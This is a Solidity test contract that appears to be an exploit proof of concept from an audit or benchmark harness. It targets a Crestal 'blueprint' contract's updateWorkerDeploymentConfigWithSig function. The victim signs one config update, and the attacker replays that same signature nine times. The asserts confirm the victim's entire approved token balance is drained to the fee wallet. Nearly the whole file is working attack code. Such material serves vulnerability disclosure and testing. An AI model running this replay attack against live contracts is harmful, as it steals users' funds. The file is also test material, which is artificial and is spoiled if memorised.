// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_391_L01_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        address victim = vm.addr(0xA11CE);
        address attacker = address(0xBADD);
        address feeWallet = address(0x7D8be0Dd8915E3511fFDDABDD631812be824f578);

        // --- admin setup: payment token + update cost ---
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 1e18);

        // --- victim setup: funds + approval for protocol payments ---
        mockToken.mint(victim, 10e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), 10e18);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        string memory proposal = "ipfs://proposal";
        string memory url = "https://crestal.network";

        // --- victim creates an agent (deployment request) ---
        vm.startPrank(victim);
        bytes32 reqId = blueprint.createAgentWithToken(projectId, proposal, dummyAddress, url, address(mockToken));
        vm.stopPrank();

        // --- a worker (attacker) picks up the request so status becomes Pickup ---
        vm.prank(attacker);
        blueprint.submitDeploymentRequest(projectId, reqId);

        // --- victim signs an update-config message and submits it once ---
        string memory newConfig = "ipfs://newconfig";
        (bytes memory sig,) = generateSignature(projectId, newConfig, "app.crestal.network");
        vm.prank(victim);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, newConfig, sig);

        assertEq(mockToken.balanceOf(victim), 9e18, "first update should charge 1 token");

        // --- attack: attacker replays the identical signed message until allowance is drained ---
        vm.startPrank(attacker);
        for (uint256 i = 0; i < 9; i++) {
            blueprint.updateWorkerDeploymentConfigWithSig(
                address(mockToken), projectId, reqId, newConfig, sig
            );
        }
        vm.stopPrank();

        // victim's entire balance was drained to the fee wallet via replayed signatures
        assertEq(mockToken.balanceOf(victim), 0, "victim funds not drained by replay");
        assertEq(mockToken.balanceOf(feeWallet), 10e18, "fee wallet absorbed all victim funds");
    }
}
